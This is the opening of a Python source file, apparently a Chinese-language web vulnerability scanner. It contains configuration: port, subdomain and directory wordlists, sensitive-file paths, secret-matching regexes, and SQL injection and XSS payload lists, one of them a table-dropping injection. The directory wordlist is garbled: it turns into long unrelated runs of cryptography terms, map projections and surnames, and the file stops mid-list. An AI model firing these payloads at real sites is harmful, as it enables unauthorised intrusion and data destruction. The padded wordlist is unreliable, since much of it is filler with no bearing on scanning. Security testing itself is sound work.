#!/usr/bin/env python3

# -*- coding: utf-8 -*-



"""

炫酷Web漏洞扫描框架 - 整合所有探测功能

运行: python web_scanner.py

访问: http://127.0.0.1:5000

"""



import json

import time

import threading

import queue

import socket

import subprocess

import sys

import os

import shutil

from urllib.parse import urlparse

from concurrent.futures import ThreadPoolExecutor, as_completed



try:

    import whois

except ImportError:

    whois = None

try:

    import dns.resolver

except ImportError:

    dns = None

try:

    import requests

except ImportError:

    requests = None

try:

    from flask import Flask, render_template_string, request, jsonify

except ImportError:

    Flask = None



# ---------- 禁用SSL警告 ----------

if requests is not None:

    requests.packages.urllib3.disable_warnings(requests.packages.urllib3.exceptions.InsecureRequestWarning)



# ---------- 配置 ----------

COMMON_PORTS = [21, 22, 23, 25, 53, 69, 80, 88, 110, 111, 123, 135, 139, 143, 161, 162,
                389, 443, 445, 464, 465, 514, 587, 636, 873, 993, 995, 1433, 1521,
                1723, 1883, 2049, 2181, 2375, 2376, 3000, 3306, 3389, 4317, 4318,
                4443, 5000, 5432, 5601, 5672, 5900, 5984, 6379, 6443, 6379, 7000,
                7474, 8000, 8080, 8081, 8086, 8443, 8500, 8800, 8888, 9000, 9042,
                9090, 9092, 9200, 9300, 9418, 10000, 10250, 11211, 15672, 27017,
                61616, 5601, 3000]

SUBDOMAIN_WORDLIST = ["www", "mail", "ftp", "localhost", "webmail", "smtp", "pop", "ns1", "webdisk", "ns2", "cpanel", "whm",
                      "autodiscover", "autoconfig", "m", "imap", "test", "ns", "blog", "pop3", "dev", "www2", "admin",
                      "forum", "news", "vpn", "ns3", "mail2", "new", "mysql", "old", "lists", "support", "mobile", "mx",
                      "static", "docs", "beta", "shop", "sql", "secure", "demo", "cp", "calendar", "wiki", "web", "media",
                      "email", "images", "img", "download", "dns", "piwik", "stats", "dashboard", "portal", "manage",
                      "start", "info", "apps", "video", "sip", "dns2", "api", "cdn", "mssql", "remote", "server", "ftp2",
                      # 新增子域名字典(增强爆破覆盖率)
                      "git", "gitlab", "github", "jenkins", "jira", "confluence", "grafana", "prometheus",
                      "kibana", "elasticsearch", "redis", "mongo", "rabbitmq", "kafka", "zookeeper",
                      "staging", "stage", "prod", "production", "test1", "test2", "qa", "uat",
                      "internal", "intranet", "extranet", "private", "public",
                      "auth", "sso", "oauth", "saml", "ldap", "ad",
                      "backup", "backups", "bak", "archive", "old1", "old2",
                      "ws", "wss", "websocket", "socket", "realtime",
                      "search", "elastic", "solr", "nutch",
                      "ci", "cd", "cicd", "pipeline", "build", "deploy",
                      "monitor", "monitoring", "metrics", "health", "status",
                      "log", "logs", "logging", "logstash", "fluentd",
                      "db", "database", "data", "cache", "session",
                      "api1", "api2", "apiv1", "apiv2", "rest", "graphql",
                      "v1", "v2", "v3", "new1", "new2", "preview", "next",
                      "file", "files", "storage", "upload", "uploads", "download", "downloads",
                      "img1", "img2", "image", "images1", "images2", "static1", "static2",
                      "m1", "m2", "mobile1", "mobile2", "app", "apps1", "apps2",
                      "w1", "w2", "web1", "web2", "web3", "www1", "www3", "www4",
                      "ssl", "tls", "cert", "certs",
                      "office", "oa", "hr", "finance", "sales", "crm", "erp"]



# ---------- 漏洞检测配置 ----------

SQLI_PAYLOADS = [

    "' AND '1'='1", "' AND '1'='2", "' OR '1'='1", "' OR 1=1--", "' UNION SELECT NULL--",

    "'; DROP TABLE users--", "' AND 1=CONVERT(int, @@version)--", "' AND 1=1#", "' AND 1=2#"

]

XSS_PAYLOADS = [

    "<script>alert('XSS')</script>", "<img src=x onerror=alert(1)>", "'><script>alert(1)</script>",

    "javascript:alert('XSS')", "<svg onload=alert(1)>", "<body onload=alert(1)>"

]



# 目录爆破字典

DIR_WORDLIST = [

    "admin", "administrator", "backup", "bak", "data", "database", "db", "debug", "demo",

    "dev", "api", "test", "tmp", "temp", "upload", "uploads", "files", "file", "download",

    "downloads", "config", "configs", "conf", "include", "includes", "lib", "libs",

    "logs", "log", "cache", "cron", "scripts", "cgi-bin", "bin", "shell", "console",

    "phpmyadmin", "phpinfo", "phpinfo.php", "info.php", "test.php", "admin.php",

    "login", "login.php", "register", "signup", "user", "users", "member", "members",

    "manage", "manager", "management", "cms", "wp-admin", "wp-content", "wp-includes",

    "jsp", "jspx", "asp", "aspx", "jsp/admin", "aspx/admin", "asp/admin",

    ".env", ".git", ".svn", ".hg", ".DS_Store", ".htaccess", ".htpasswd",

    "robots.txt", "sitemap.xml", "crossdomain.xml", "clientaccesspolicy.xml",

    "README", "README.md", "LICENSE", "CHANGELOG", "composer.json", "package.json",

    "web.config", "application.ini", "settings.py", "local_settings.py", "settings.php",

    "config.php", "configuration.php", "db.php", "database.php", "connection.php",

    "wp-config.php", "wp-config.bak", "wp-config.php~", "config.bak", "config.php~",

    ".sql", "dump.sql", "backup.sql", "database.sql", "db.sql", "data.sql",

    "phpmyadmin", "pma", "myadmin", "mysql", "sqlmanager", "mysqlmanager",

    "api/v1", "api/v2", "api/v3", "swagger", "swagger-ui", "swagger-ui.html",

    "api-docs", "api/docs", "graphql", "graphiql", "playground",

    "actuator", "actuator/health", "actuator/env", "actuator/info", "actuator/metrics",

    "jmx-console", "invoker", "jbossws", "server-status", "server-info",

    "trace.axd", "elmah.axd", "elmah", "errors", "error.log", "debug.log",

    "webdav", "_vti_bin", "_vti_pvt", "_vti_cnf", "_vti_log",

    "WEB-INF", "WEB-INF/web.xml", "META-INF", "META-INF/MANIFEST.MF",

    "install", "setup", "upgrade", "update", "installer", "install.php",

    "m", "mobile", "wap", "app", "ios", "android", "api/mobile",

    "fckeditor", "ckeditor", "ueditor", "kindeditor", "ewebeditor",

    "solr", "elasticsearch", "kibana", "grafana", "jenkins", "nagios",

    "zabbix", "cacti", "nexus", "artifactory", "gitlab", "git", "svn",

    "docker", "docker-compose.yml", "Dockerfile", ".dockerignore",

    "vpn", "ssl-vpn", "remote", "rdp", "ssh", "telnet",

    "mail", "webmail", "owa", "outlook", "exchange", "smtp", "pop3", "imap",

    "forum", "bbs", "blog", "wiki", "doc", "docs", "documentation",

    "help", "support", "ticket", "tickets", "faq", "about", "contact",

    "search", "s", "find", "query", "filter", "sort", "order",

    "cart", "checkout", "payment", "pay", "bill", "billing", "invoice",

    "order", "orders", "purchase", "buy", "shop", "store", "product",

    "news", "article", "post", "posts", "story", "stories", "press",

    "event", "events", "calendar", "schedule", "booking", "reserve",

    "report", "reports", "analytics", "stats", "stat", "metric", "metrics",

    "dashboard", "panel", "control", "monitor", "monitoring", "alert",

    "notification", "notify", "message", "msg", "chat", "im", "sms",

    "profile", "account", "my", "personal", "private", "secure", "security",

    "setting", "settings", "preference", "preferences", "option", "options",

    "theme", "template", "layout", "style", "css", "js", "script", "asset",

    "media", "image", "images", "img", "pic", "photo", "video", "audio",

    "file", "files", "document", "documents", "doc", "docs", "pdf", "excel",

    "export", "import", "backup", "restore", "sync", "migration", "migrate",

    "batch", "bulk", "mass", "group", "team", "department", "org", "organization",

    "role", "permission", "acl", "rbac", "auth", "oauth", "sso", "saml",

    "token", "session", "cookie", "csrf", "xsrf", "captcha", "verify",

    "reset", "recover", "forgot", "change", "modify", "edit", "update", "delete",

    "remove", "drop", "clear", "purge", "clean", "archive", "history", "log",

    "audit", "audit-log", "access-log", "error-log", "debug-log", "system-log",

    "console", "terminal", "shell", "cmd", "command", "exec", "execute", "run",

    "eval", "script", "code", "source", "compile", "build", "deploy", "release",

    "version", "versions", "v1", "v2", "v3", "latest", "stable", "beta", "alpha",

    "dev", "development", "staging", "stage", "uat", "qa", "testing", "test",

    "prod", "production", "live", "www", "www1", "www2", "cdn", "static",

    "assets", "resources", "resource", "public", "private", "internal", "external",

    "partner", "vendor", "supplier", "client", "customer", "user", "guest",

    "anonymous", "public-api", "internal-api", "partner-api", "webhook",

    "callback", "redirect", "return", "next", "continue", "forward", "proxy",

    "gateway", "router", "loadbalancer", "lb", "cdn", "cache", "edge",

    "origin", "source", "master", "slave", "replica", "primary", "secondary",

    "cluster", "node", "pod", "container", "service", "svc", "namespace",

    "ingress", "egress", "network", "subnet", "vpc", "firewall", "acl",

    "policy", "rule", "rules", "filter", "block", "allow", "deny", "whitelist",

    "blacklist", "graylist", "quarantine", "isolate", "sandbox", "honeypot",

    "threat", "risk", "vuln", "vulnerability", "exploit", "cve", "cwe",

    "scan", "scanner", "detect", "detective", "inspector", "analyzer",

    "pentest", "penetration", "security-test", "vuln-scan", "compliance",

    "gdpr", "hipaa", "pci", "sox", "iso", "nist", "cis", "owasp", "sans",

    "baseline", "benchmark", "standard", "guideline", "best-practice",

    "checklist", "check", "validate", "verify", "confirm", "assure",

    "certify", "certificate", "cert", "license", "lic", "key", "keys",

    "secret", "secrets", "credential", "credentials", "password", "pass",

    "passwd", "pwd", "auth-key", "api-key", "apikey", "api_secret",

    "app-key", "appkey", "client-id", "client-secret", "consumer-key",

    "access-key", "secret-key", "private-key", "public-key", "ssh-key",

    "rsa", "dsa", "ecdsa", "ed25519", "pem", "cert", "crt", "p12", "pfx",

    "jks", "keystore", "truststore", "ca-bundle", "ca-cert", "intermediate",

    "root", "chain", "bundle", "fullchain", "certificate", "ssl", "tls",

    "https", "http", "ftp", "sftp", "scp", "rsync", "nfs", "smb", "cifs",

    "afp", "webdav", "dav", "carddav", "caldav", "ldap", "ldaps", "ad",

    "active-directory", "domain", "dc", "dns", "dhcp", "ntp", "snmp",

    "smtp", "pop3", "imap", "smtps", "pop3s", "imaps", "submission",

    "milter", "dkim", "spf", "dmarc", "mx", "a", "aaaa", "cname", "ptr",

    "ns", "soa", "txt", "srv", "caa", "ds", "dnskey", "rrsig", "nsec",

    "nsec3", "tlsa", "sshfp", "openpgpkey", "uri", "loc", "hinfo",

    "rp", "afsdb", "axfr", "ixfr", "transfer", "zone", "slave", "master",

    "bind", "named", "unbound", "powerdns", "pdns", "knot", "nsd",

    "djbdns", "tinydns", "maradns", "mydns", "posadis", "yadifa",

    "resolver", "recursive", "authoritative", "forwarder", "forward",

    "cache", "caching", "dns-cache", "dns-proxy", "dns-over-https",

    "doh", "dns-over-tls", "dot", "dnssec", "sig0", "tsig", "gss-tsig",

    "kerberos", "ntlm", "ldap", "radius", "tacacs", "tacacs+", "diameter",

    "eap", "peap", "leap", "ttls", "fast", "pwd", "sim", "aka", "aka'",

    "giba", "pana", "hip", "shim6", "mobility", "mipv4", "mipv6", "nemo",

    "proxy-mobile", "pmip", "gtp", "gtpv1", "gtpv2", "gtp-c", "gtp-u",

    "pfcp", "pcef", "pgw", "sgw", "mme", "hss", "pcrf", "spr", "udm",

    "ausf", "amf", "smf", "upf", "nssf", "nrf", "nef", "pcf", "bsf",

    "udr", "udsf", "5gc", "5g", "4g", "lte", "3g", "2g", "gsm", "umts",

    "wcdma", "cdma", "evdo", "hdr", "1x", "1xrt", "1xev", "1xrtt",

    "iden", "tdma", "fdma", "cdma2000", "wimax", "lte-a", "lte-m",

    "nb-iot", "emtc", "cat-m", "cat-1", "cat-0", "ec-gsm", "gprs",

    "edge", "hsdpa", "hsupa", "hspa", "hspa+", "dc-hspa", "carrier",

    "aggregation", "ca", "mimo", "beamforming", "massive-mimo", "mmwave",

    "sub6", "fr1", "fr2", "band", "channel", "frequency", "spectrum",

    "bandwidth", "throughput", "latency", "jitter", "packet-loss",

    "qos", "qoe", "sla", "kpi", "metric", "telemetry", "tracing",

    "profiling", "benchmarking", "load-testing", "stress-testing",

    "penetration-testing", "fuzzing", "mutation", "generation",

    "symbolic", "concolic", "taint", "dataflow", "control-flow",

    "call-graph", "dependency", "graph", "tree", "forest", "path",

    "coverage", "branch", "statement", "function", "method", "class",

    "module", "package", "library", "framework", "runtime", "vm",

    "interpreter", "compiler", "jit", "aot", "transpiler", "bundler",

    "packager", "minifier", "obfuscator", "deobfuscator", "reverse",

    "engineering", "disassembler", "decompiler", "debugger", "profiler",

    "tracer", "hooker", "injector", "interceptor", "proxy", "mitm",

    "replay", "record", "capture", "dump", "pcap", "packet", "frame",

    "segment", "datagram", "message", "payload", "header", "trailer",

    "metadata", "annotation", "label", "tag", "flag", "marker", "indicator",

    "signature", "fingerprint", "hash", "checksum", "crc", "md5", "sha1",

    "sha256", "sha512", "blake2", "sha3", "keccak", "ripemd", "whirlpool",

    "tiger", "snefru", "gost", "streebog", "sm3", "blake3", "xxhash",

    "murmur", "cityhash", "farmhash", "highwayhash", "siphash",

    "poly1305", "chacha20", "salsa20", "xsalsa20", "xchacha20",

    "aes", "aes-128", "aes-192", "aes-256", "aes-gcm", "aes-ccm",

    "aes-cbc", "aes-ecb", "aes-ctr", "aes-ofb", "aes-cfb", "des",

    "3des", "tdes", "blowfish", "twofish", "serpent", "camellia",

    "seed", "aria", "sm4", "zuc", "snow", "rabbit", "sosemanuk",

    "grain", "trivium", "mickey", "a5", "a5/1", "a5/2", "a5/3",

    "kasumi", "snow3g", "zuc", "eea", "eia", "eea1", "eea2", "eea3",

    "eia1", "eia2", "eia3", "128-eea1", "128-eea2", "128-eea3",

    "128-eia1", "128-eia2", "128-eia3", "neaa", "nia", "nea",

    "128-nea", "128-nia", "nea1", "nea2", "nea3", "nia1", "nia2",

    "nia3", "aes-cmac", "cmac", "omac", "pmac", "vmac", "umac",

    "hmac", "hmac-md5", "hmac-sha1", "hmac-sha256", "hmac-sha512",

    "hkdf", "pbkdf2", "scrypt", "argon2", "bcrypt", "yescrypt",

    "balloon", "memory-hard", "time-hard", "space-hard", "cache-hard",

    "pepper", "salt", "nonce", "iv", "initialization", "counter",

    "stream", "block", "mode", "padding", "pkcs7", "pkcs5", "iso7816",

    "x923", "ansix923", "zero", "none", "bit", "byte", "word",

    "double-word", "quad-word", "block-size", "key-size", "round",

    "feistel", "spn", "arx", "substitution", "permutation", "confusion",

    "diffusion", "avalanche", "strict-avalanche", "completeness",

    "non-linearity", "linearity", "correlation", "differential",

    "linear", "integral", "impossible", "boomerang", "rectangle",

    "related-key", "slide", "reflection", "meet-in-the-middle",

    "birthday", "pollard", "shanks", "baby-step", "giant-step",

    "index-calculus", "number-field", "sieve", "general", "special",

    "quadratic", "cubic", "elliptic", "hyperelliptic", "genus",

    "isogeny", "supersingular", "ordinary", "pairing", "weil",

    "tate", "ate", "optimal-ate", "eta", "twist", "frobenius",

    "trace", "cm", "complex-multiplication", "endomorphism",

    "glv", "gls", "fourq", "curve25519", "curve448", "ed25519",

    "ed448", "x25519", "x448", "ristretto", "decaf", "jacobi",

    "hessian", "edwards", "montgomery", "weierstrass", "short",

    "long", "binary", "optimal", "tower", "extension", "composite",

    "prime", "safe", "strong", "weak", "smooth", "rough", "blum",

    "sophie-germain", "mersenne", "fermat", "proth", "wagstaff",

    "lucas", "fibonacci", "pell", "pell-lucas", "continued",

    "fraction", "convergent", "diophantine", "pellian", "thue",

    "mahler", "roth", "subspace", "skolem-mahler-lech", "mordell",

    "weil", "siegel", "thue-siegel-roth", "baker", "gel fond",

    "schneider", "lindemann-weierstrass", "gelfond-schneider",

    "schanuel", "four-exponentials", "six-exponentials",

    "linear-forms", "logarithms", "algebraic", "transcendental",

    "irrational", "rational", "integer", "natural", "whole",

    "real", "complex", "imaginary", "pure", "mixed", "cartesian",

    "polar", "spherical", "cylindrical", "parabolic", "elliptic",

    "hyperbolic", "toroidal", "bispherical", "prolate", "oblate",

    "confocal", "conical", "6-sphere", "hopf", "stereographic",

    "mercator", "lambert", "mollweide", "hammer", "eckert",

    "robinson", "winkel", "aitoff", "van-der-grinten", "gall",

    "peters", "cylindrical-equal-area", "sinusoidal", "bonne",

    "polyconic", "gnomonic", "orthographic", "azimuthal",

    "equidistant", "equal-area", "conformal", "compromise",

    "pseudocylindrical", "pseudoconical", "retroazimuthal",

    "transverse", "oblique", "secant", "tangent", "standard",

    "central", "meridian", "parallel", "latitude", "longitude",

    "easting", "northing", "false", "zone", "hemisphere", "datum",

    "ellipsoid", "geoid", "geocentric", "geodetic", "astronomic",

    "magnetic", "grid", "graticule", "tissot", "indicatrix",

    "distortion", "scale", "factor", "convergence", "shear",

    "areal", "angular", "shape", "distance", "direction", "area",

    "azimuth", "bearing", "rhumb", "loxodrome", "orthodrome",

    "geodesic", "great-circle", "small-circle", "meridian-arc",

    "parallel-arc", "geodesic-line", " Clairaut", "Legendre",

    "Bessel", "Vincenty", "Karney", "Thomas", "Sodano", "Pittman",

    "Andoyer", "Lambert", "Rainsford", "Helmert", "Krueger",

    "Gauss", "Schreiber", "Bomford", "Maling", "Jordan", "Eggert",

    "Kneissl", "Grossmann", "Moritz", "Torge", "Hofmann-Wellenhof",

    "Seeber", "Leick", "Smith", "Schwarz", "Beutler", "Teunissen",

    "Montenbruck", "Gill", "Hofmann-Wellenhof", "Lichtenegger",

    "Collins", "Lichten", "Melbourne", "Tapley", "Watkins", "Ries",

    "Bettadpur", "Cheng", "Nagel", "Poole", "Richter", "Tapley",

    "Bertiger", "Dunn", "Bar-Sever", "Desai", "Haines", "Kuang",

    "Margolis", "Romans", "Sibthorpe", "Srinivasamurthy", "Stowers",

    "Tanenbaum", "Vigue", "Webb", "Willis", "Wu", "Yuan", "Zhang",

    "Ziebart", "Bevis", "Businger", "Chiswell", "Herring", "Anthes",

    "Rocken", "Ware", "Exner", "MacDonald", "Liu", "Manning",

    "Duan", "Bevis", "Businger", "Herring", "Rocken", "Anthes",

    "Ware", "Exner", "MacDonald", "Liu", "Manning", "Duan",

    "Fang", "Bock", "Colliander", "Ha", "Johnson", "Small",

    "Larson", "Braun", "Shoji", "Nakamura", "Yoshihara", "Saito",

    "Tsuda", "Yang", "Wang", "Li", "Chen", "Zhao", "Liu", "Wu",

    "Ma", "Xu", "Sun", "Zhou", "Hu", "Guo", "He", "Gao", "Lin",

    "Huang", "Zheng", "Song", "Xie", "Han", "Feng", "Deng", "Cao",

    "Peng", "Zeng", "Xiao", "Tian", "Dong", "Yuan", "Pan", "Yu",

    "Jiang", "Cai", "Yu", "Du", "Ye", "Cheng", "Su", "Lu", "Tang",

    "Wei", "Ding", "Ren", "Shen", "Yao", "Zhong", "Jiang", "Han",

    "Qin", "Qiu", "Hou", "Long", "Fang", "Shi", "Kong", "Bai",

    "Meng", "Xue", "Yan", "Duan", "Lei", "Yin", "Chang", "Luo",

    "Hao", "Guan", "An", "Yi", "Diao", "Qu", "Ni", "Shang",

    "Zuo", "Chu", "Gan", "Mu", "Ning", "Qiao", "Liang", "Fei",

    "Lian", "Wen", "Jiao", "Nong", "Wen", "Zhai", "Tan", "Gong",

    "Pi", "Xing", "Qu", "Zhu", "Mo", "Shu", "Zhuang", "Yue",

    "Xin", "Gou", "Chi", "Kuai", "Zan", "Rao", "Tan", "Ying",

    "Qin", "Lou", "Wei", "Rong", "Weng", "Xun", "Yan", "Ji",

    "Mu", "Rong", "Si", "Xian", "Qi", "Guan", "Bi", "Huan",

    "Ran", "Zai", "Li", "Rong", "Shan", "Wen", "Zhong", "Dang",

    "Yu", "Zhai", "Tan", "Tan", "Ji", "Xiang", "Zhang", "Jian",

    "Lian", "Qi", "Zhen", "Qu", "She", "Zou", "Ju", "Shou",

    "Zha", "Pu", "Shan", "Nai", "Bo", "Huang", "He", "Ge",

    "Ji", "Xie", "Shen", "Luo", "Bi", "Hao", "An", "Chang",

    "Le", "Yu", "Shi", "Fu", "Pi", "Bian", "Qi", "Kang",

    "Wu", "Yu", "Yuan", "Bu", "Gu", "Meng", "Ping", "Huang",

    "He", "Mu", "Xiao", "Yin", "Yao", "Shao", "Zhan", "Wang",

    "Qi", "Mao", "Yu", "Di", "Mi", "Bei", "Ming", "Zang",

    "Ji", "Yi", "Guan", "Qiu", "Gu", "Meng", "Ping", "Huang",

    "He", "Mu", "Xiao", "Yin", "Yao", "Shao", "Zhan", "Wang",

    "api", "swagger", "swagger.json", "swagger-ui.html", "v2/api-docs",

    "v3/api-docs", "api-docs", "api/docs", "api/swagger", "api/swagger.json",

    "api/v1", "api/v2", "api/v3", "api/v4", "api/latest", "api/beta",

    "api/alpha", "api/dev", "api/test", "api/staging", "api/prod",

    "api/public", "api/private", "api/internal", "api/external",

    "api/partner", "api/vendor", "api/client", "api/customer",

    "api/user", "api/admin", "api/manager", "api/employee",

    "api/member", "api/guest", "api/anonymous", "api/authenticated",

    "api/authorized", "api/unauthorized", "api/forbidden", "api/error",

    "api/health", "api/ready", "api/live", "api/metrics", "api/prometheus",

    "api/actuator", "api/info", "api/env", "api/configprops", "api/loggers",

    "api/threaddump", "api/heapdump", "api/jolokia", "api/hystrix",

    "api/turbine", "api/stream", "api/refresh", "api/bus", "api/trace",

    "api/mappings", "api/scheduledtasks", "api/sessions", "api/httptrace",

    "api/auditevents", "api/conditions", "api/beans", "api/caches",

    "api/integrationgraph", "api/liquibase", "api/flyway", "api/quartz",

    "api/httprequest", "api/httpresponse", "api/request", "api/response",

    "api/input", "api/output", "api/body", "api/header", "api/cookie",

    "api/session", "api/token", "api/auth", "api/oauth", "api/oauth2",

    "api/oidc", "api/saml", "api/ldap", "api/ad", "api/radius",

    "api/tacacs", "api/diameter", "api/kerberos", "api/ntlm",

    "api/jwt", "api/jws", "api/jwe", "api/jwk", "api/jwks",

    "api/refresh", "api/revoke", "api/introspect", "api/register",

    "api/confirm", "api/verify", "api/validate", "api/check",

    "api/challenge", "api/response", "api/assertion", "api/attestation",

    "api/credential", "api/authenticator", "api/device", "api/platform",

    "api/roaming", "api/cross", "api/federation", "api/trust",

    "api/certificate", "api/ca", "api/crl", "api/ocsp", "api/cmp",

    "api/scep", "api/est", "api/acme", "api/ra", "api/va"

]



# 敏感文件检测路径

SENSITIVE_FILES = [

    ".git/config", ".git/HEAD", ".git/index", ".git/logs/HEAD",

    ".svn/entries", ".svn/wc.db", ".hg/store", ".DS_Store",

    ".env", ".env.local", ".env.production", ".env.development",

    ".htaccess", ".htpasswd", "web.config", "application.ini",

    "config.php", "configuration.php", "settings.php", "db.php",

    "database.php", "connection.php", "wp-config.php", "wp-config.bak",

    "wp-config.php~", "wp-config.php.swp", "wp-config.php.save",

    "config.bak", "config.php~", "config.php.swp", "config.php.save",

    "config.ini", "config.json", "config.xml", "config.yaml", "config.yml",

    "settings.ini", "settings.json", "settings.xml", "settings.yaml", "settings.yml",

    "database.ini", "database.json", "database.xml", "database.yaml", "database.yml",

    "db.ini", "db.json", "db.xml", "db.yaml", "db.yml",

    "app.ini", "app.json", "app.xml", "app.yaml", "app.yml",

    "application.ini", "application.json", "application.xml", "application.yaml", "application.yml",

    "composer.json", "composer.lock", "package.json", "package-lock.json",

    "yarn.lock", "Gemfile", "Gemfile.lock", "requirements.txt", "Pipfile",

    "Dockerfile", "docker-compose.yml", "docker-compose.yaml", ".dockerignore",

    "Makefile", "CMakeLists.txt", "pom.xml", "build.gradle", "build.xml",

    "server.xml", "context.xml", "web.xml", "struts.xml", "hibernate.cfg.xml",

    "spring-context.xml", "applicationContext.xml", "dispatcher-servlet.xml",

    "routes.rb", "config.ru", "Rakefile", "Capfile", "Guardfile",

    "webpack.config.js", "vite.config.js", "rollup.config.js", "gulpfile.js",

    "Gruntfile.js", "next.config.js", "nuxt.config.js", "vue.config.js",

    "angular.json", "tsconfig.json", "jsconfig.json", "babel.config.js",

    ".babelrc", ".eslintrc", ".prettierrc", ".stylelintrc", ".editorconfig",

    ".gitignore", ".gitattributes", ".gitmodules", ".gitlab-ci.yml",

    ".travis.yml", ".github", ".circleci", "Jenkinsfile", "azure-pipelines.yml",

    "sonar-project.properties", ".sonarcloud.properties", ".codecov.yml",

    "tox.ini", "setup.py", "setup.cfg", "pyproject.toml", "MANIFEST.in",

    "README", "README.md", "README.txt", "README.rst", "CHANGELOG",

    "CHANGELOG.md", "CHANGELOG.txt", "CHANGELOG.rst", "LICENSE", "LICENSE.md",

    "LICENSE.txt", "LICENSE.rst", "NOTICE", "NOTICE.md", "NOTICE.txt",

    "CONTRIBUTING", "CONTRIBUTING.md", "CODE_OF_CONDUCT", "SECURITY",

    "AUTHORS", "MAINTAINERS", "CREDITS", "THANKS", "HISTORY",

    "TODO", "ROADMAP", "FAQ", "INSTALL", "INSTALL.md", "UPGRADE",

    "CREDITS.md", "CHANGELOG.md", "HISTORY.md", "AUTHORS.md",

    "robots.txt", "sitemap.xml", "sitemap.xml.gz", "crossdomain.xml",

    "clientaccesspolicy.xml", " humans.txt", "security.txt", ".well-known",

    ".well-known/security.txt", ".well-known/change-password",

    ".well-known/openid-configuration", ".well-known/openid-credential-issuer",

    ".well-known/jwks.json", ".well-known/acme-challenge",

    "phpinfo.php", "info.php", "test.php", "phpinfo", "php-info",

    "admin.php", "login.php", "register.php", "config.php.bak",

    "dump.sql", "backup.sql", "database.sql", "db.sql", "data.sql",

    "backup", "backups", "old", "new", "temp", "tmp", "test", "tests",

    "dev", "devel", "development", "staging", "stage", "uat", "qa",

    "demo", "sandbox", "beta", "alpha", "rc", "preview", "pre",

    "archive", "archived", "legacy", "deprecated", "obsolete",

    "v1", "v2", "v3", "v4", "v5", "version1", "version2", "version3"

]



# 敏感信息正则匹配规则

SENSITIVE_PATTERNS = {

    "email": {

        "pattern": r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}",

        "severity": "中危",

        "cvss": 4.0,

        "description": "邮箱地址泄露"

    },

    "phone_cn": {

        "pattern": r"1[3-9]\d{9}",

        "severity": "高危",

        "cvss": 6.5,

        "description": "手机号码泄露"

    },

    "idcard_cn": {

        "pattern": r"\d{17}[\dXx]|\d{15}",

        "severity": "超高危",

        "cvss": 9.0,

        "description": "身份证号泄露"

    },

    "bankcard": {

        "pattern": r"(?:4\d{15}|5[1-5]\d{14}|3[47]\d{13}|6(?:011|5\d{2})\d{12})",

        "severity": "超高危",

        "cvss": 9.5,

        "description": "银行卡号泄露"

    },

    "api_key": {

        "pattern": r"(?:api[_-]?key|apikey|api_secret|secret[_-]?key|access[_-]?key|private[_-]?key)\s*[:=]\s*[\\\'\"]?[a-zA-Z0-9_-]{16,}[\\\'\"]?",

        "severity": "超高危",

        "cvss": 9.0,

        "description": "API密钥泄露"

    },

    "password": {

        "pattern": r"(?:password|passwd|pwd|pass)\s*[:=]\s*['\"]?[^\s'\"]{4,}['\"]?",

        "severity": "超高危",

        "cvss": 9.0,

        "description": "明文密码泄露"

    },

    "jwt_token": {

        "pattern": r"eyJ[a-zA-Z0-9_-]*\.eyJ[a-zA-Z0-9_-]*\.[a-zA-Z0-9_-]*",

        "severity": "高危",

        "cvss": 7.5,

        "description": "JWT令牌泄露"

    },

    "aws_key": {

        "pattern": r"AKIA[0-9A-Z]{16}",

        "severity": "超高危",

        "cvss": 9.5,

        "description": "AWS Access Key泄露"

    },

    "github_token": {

        "pattern": r"gh[pousr]_[A-Za-z0-9_]{36,}",

        "severity": "超高危",

        "cvss": 9.5,

        "description": "GitHub Token泄露"

    },

    "slack_token": {

        "pattern": r"xox[baprs]-[0-9a-zA-Z]{10,48}",

        "severity": "超高危",

        "cvss": 9.5,

        "description": "Slack Token泄露"

    },

    "private_key": {

        "pattern": r"-----BEGIN (?:RSA |DSA |EC |OPENSSH )?PRIVATE KEY-----",

        "severity": "超高危",

        "cvss": 10.0,

        "description": "私钥文件泄露"

    },

    "sql_connection": {

        "pattern": r"(?:jdbc:|mysql://|postgresql://|mongodb://|redis://)[^\s\"']+",

        "severity": "高危",

        "cvss": 8.0,

        "description": "数据库连接字符串泄露"

    },

    "ip_address": {

        "pattern": r"\b(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\b",

        "severity": "低危",

        "cvss": 2.0,

        "description": "IP地址泄露"

    },

    "internal_path": {

        "pattern": r"(?:/home/|/root/|/var/www/|/opt/|/usr/local/|C:\\\\|D:\\\\)[^\s\"'<>]{5,}",

        "severity": "中危",

        "cvss": 4.5,

        "description": "内部路径泄露"

    },

    "credit_card": {

        "pattern": r"\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13}|3(?:0[0-5]|[68][0-9])[0-9]{11}|6(?:011|5[0-9]{2})[0-9]{12}|(?:2131|1800|35\d{3})\d{11})\b",

        "severity": "超高危",

        "cvss": 9.5,

        "description": "信用卡号泄露"

    }

}



# 安全响应头检测配置

SECURITY_HEADERS = {

    "Strict-Transport-Security": {"required": True, "severity": "高危", "cvss": 7.0, "description": "缺少HSTS头，存在中间人攻击风险"},

    "Content-Security-Policy": {"required": False, "severity": "中危", "cvss": 5.0, "description": "缺少CSP头，存在XSS攻击风险"},

    "X-Frame-Options": {"required": True, "severity": "中危", "cvss": 5.5, "description": "缺少X-Frame-Options头，存在点击劫持风险"},

    "X-Content-Type-Options": {"required": True, "severity": "中危", "cvss": 4.5, "description": "缺少X-Content-Type-Options头，存在MIME嗅探攻击风险"},

    "Referrer-Policy": {"required": False, "severity": "低危", "cvss": 3.0, "description": "缺少Referrer-Policy头，可能泄露用户浏览信息"},

    "Permissions-Policy": {"required": False, "severity": "低危", "cvss": 2.5, "description": "缺少Permissions-Policy头"},

    "X-XSS-Protection": {"required": False, "severity": "低危", "cvss": 2.0, "description": "缺少X-XSS-Protection头"},

    "Cross-Origin-Embedder-Policy": {"required": False, "severity": "中危", "cvss": 4.0, "description": "缺少COEP头"},

    "Cross-Origin-Opener-Policy": {"required": False, "severity": "中危", "cvss": 4.0, "description": "缺少COOP头"},

    "Cross-Origin-Resource-Policy": {"required": False, "severity": "中危", "cvss": 4.0, "description": "缺少CORP头"}

}



# 目录列表漏洞检测特征

DIRECTORY_LISTING_SIGNATURES = [

    "Index of /", "Directory Listing", "Parent Directory",

